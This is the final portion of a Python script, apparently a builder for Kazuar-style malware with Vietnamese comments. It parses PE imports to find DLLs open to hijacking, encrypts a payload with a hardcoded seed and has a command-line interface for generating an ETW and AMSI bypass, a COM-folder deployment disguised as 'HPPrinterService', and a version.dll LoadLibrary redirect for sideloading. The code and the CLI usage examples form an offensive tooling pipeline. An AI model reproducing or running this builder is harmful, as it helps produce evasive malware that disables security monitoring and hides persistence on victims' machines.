                                            functions.append(data[hint_off+2:fname_end].decode(
                                                "ascii", errors="replace"))
                                        except (ValueError, UnicodeDecodeError):
                                            pass
                                f_idx += 1
                    import_details[dll_n] = functions
                idx += 1

    return {
        "filename": os.path.basename(filepath),
        "is_exe": not is_dll,
        "is_64bit": is_64bit,
        "is_signed": sec_size > 0,
        "imports": imports,
        "import_details": import_details,
    }


def print_hijack_analysis(filepath: str):
    pe_info = analyze_pe_imports(filepath)

    print(f"\n  DLL HIJACK ANALYSIS: {pe_info['filename']}")
    print(f"  {'='*50}")
    print(f"  Type:    {'EXE' if pe_info['is_exe'] else 'DLL'}")
    print(f"  Arch:    {'x64' if pe_info['is_64bit'] else 'x86'}")
    print(f"  Signed:  {'Yes' if pe_info['is_signed'] else 'No'}")
    print(f"  Imports: {len(pe_info['imports'])} DLLs")

    high, medium = [], []
    for dll_n in pe_info["imports"]:
        dl = dll_n.lower()
        funcs = pe_info["import_details"].get(dll_n, [])
        if dl in KNOWN_DLLS:
            continue
        elif dl in COMMONLY_HIJACKED:
            high.append((dll_n, len(funcs), "Thuong bi hijack"))
        elif not dl.startswith("api-ms-"):
            medium.append((dll_n, len(funcs), "Co the hijack"))

    if high:
        print(f"\n  --- HIGH RISK ---")
        for name, cnt, note in high:
            print(f"  [{name}] {cnt} functions — {note}")
    if medium:
        print(f"\n  --- MEDIUM RISK ---")
        for name, cnt, note in medium:
            print(f"  [{name}] {cnt} functions — {note}")

    return pe_info


# ===== Builder: combine features + encrypt =====

def build_all(input_path: str, output_dir: str, seed: str,
              features: list[str],
              dll_name: str = "version.dll",
              namespace_path: str = "C:\\",
              folder_name: str = "HPPrinterService") -> list[str]:
    """Full build: encrypt payload + generate feature artifacts."""
    os.makedirs(output_dir, exist_ok=True)
    all_files = []

    with open(input_path, "rb") as f:
        payload = f.read()
    print(f"[*] Input: {input_path} ({len(payload)} bytes)")
    print(f"[*] Seed: \"{seed}\"")
    print(f"[*] Features: {', '.join(features)}")
    print()

    # Encrypt payload (if kazuar_encrypt available)
    if encrypt_payload:
        encrypted = encrypt_payload(payload, seed)
        enc_path = os.path.join(output_dir, "payload.enc")
        with open(enc_path, "wb") as f:
            f.write(encrypted)
        all_files.append(enc_path)
        print(f"  [+] Encrypted: {len(payload)} -> {len(encrypted)} bytes")
        print(f"      Saved: {enc_path}")
    else:
        print("  [!] kazuar_encrypt not found — skipping encryption")
        print("      Tao file kazuar_encrypt.py voi ham encrypt_payload(data, seed) -> bytes")
        enc_path = os.path.join(output_dir, "payload.raw")
        with open(enc_path, "wb") as f:
            f.write(payload)
        all_files.append(enc_path)

    print()

    # Generate feature artifacts
    if "bypass" in features:
        feat_dir = os.path.join(output_dir, "bypass")
        all_files.extend(generate_etw_amsi_bypass(feat_dir))
        print()

    if "deploy" in features:
        feat_dir = os.path.join(output_dir, "deploy")
        all_files.extend(generate_com_folder_deploy(feat_dir, namespace_path, folder_name))
        print()

    if "redirect" in features:
        feat_dir = os.path.join(output_dir, "redirect")
        all_files.extend(generate_loadlibrary_redirect(feat_dir, dll_name))
        print()

    print(f"[+] Build complete: {len(all_files)} files in {output_dir}")
    return all_files


# ===== CLI =====

def main():
    parser = argparse.ArgumentParser(
        description="Kazuar v3 Builder — 3 POC Features",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""Vi du:
  # Feature 1: ETW & AMSI bypass
  python kazuar_builder.py bypass -o output/

  # Feature 2: COM folder deploy
  python kazuar_builder.py deploy -o output/ --namespace C:\\ --folder MyDir

  # Feature 3: LoadLibrary redirect
  python kazuar_builder.py redirect -o output/ --dll version.dll

  # Full build (encrypt + all features)
  python kazuar_builder.py build -i payload.bin -o output/ --seed "2337973361" --features bypass,deploy,redirect

  # DLL hijack analysis
  python kazuar_builder.py hijack -i target.exe"""
    )

    sub = parser.add_subparsers(dest="command")

    # bypass
    bp = sub.add_parser("bypass", help="Generate ETW & AMSI bypass (POC 1)")
    bp.add_argument("-o", "--output", required=True, help="Output directory")
    bp.add_argument("--etw", action="store_true", default=True, help="Enable ETW bypass")
    bp.add_argument("--amsi", action="store_true", default=True, help="Enable AMSI bypass")
    bp.add_argument("--no-etw", action="store_true", help="Disable ETW bypass")
    bp.add_argument("--no-amsi", action="store_true", help="Disable AMSI bypass")

    # deploy
    dp = sub.add_parser("deploy", help="Generate COM folder deploy (POC 2)")
    dp.add_argument("-o", "--output", required=True, help="Output directory")
    dp.add_argument("--namespace", default="C:\\", help="Namespace path (default: C:\\)")
    dp.add_argument("--folder", default="HPPrinterService", help="Folder name")
    dp.add_argument("--no-ps1", action="store_true", help="Skip PS1 script")

    # redirect
    rd = sub.add_parser("redirect", help="Generate LoadLibrary redirect DLL (POC 3)")
    rd.add_argument("-o", "--output", required=True, help="Output directory")
    rd.add_argument("--dll", default="version.dll", help="DLL name (default: version.dll)")
    rd.add_argument("--target-exe", help="Target EXE to parse imports from")

    # build (all features + encrypt)
    bd = sub.add_parser("build", help="Full build: encrypt + features")
    bd.add_argument("-i", "--input", required=True, help="Payload file")
    bd.add_argument("-o", "--output", required=True, help="Output directory")
    bd.add_argument("-s", "--seed", default="2337973361", help="Encryption seed")
    bd.add_argument("--features", default="bypass,deploy,redirect",
                    help="Features to include (comma-separated: bypass,deploy,redirect)")
    bd.add_argument("--dll", default="version.dll")
    bd.add_argument("--namespace", default="C:\\")
    bd.add_argument("--folder", default="HPPrinterService")

    # hijack
    hj = sub.add_parser("hijack", help="Analyze PE for DLL hijack")
    hj.add_argument("-i", "--input", required=True, help="PE file")

    args = parser.parse_args()

    if not args.command:
        parser.print_help()
        return

    if args.command == "bypass":
        etw = not args.no_etw
        amsi = not args.no_amsi
        generate_etw_amsi_bypass(args.output, enable_etw=etw, enable_amsi=amsi)

    elif args.command == "deploy":
        generate_com_folder_deploy(args.output, args.namespace, args.folder,
                                   generate_ps1=not args.no_ps1)

    elif args.command == "redirect":
        generate_loadlibrary_redirect(args.output, args.dll, args.target_exe)

    elif args.command == "build":
        features = [f.strip() for f in args.features.split(",")]
        build_all(args.input, args.output, args.seed, features,
                  dll_name=args.dll, namespace_path=args.namespace,
                  folder_name=args.folder)

    elif args.command == "hijack":
        print_hijack_analysis(args.input)


if __name__ == "__main__":
    main()
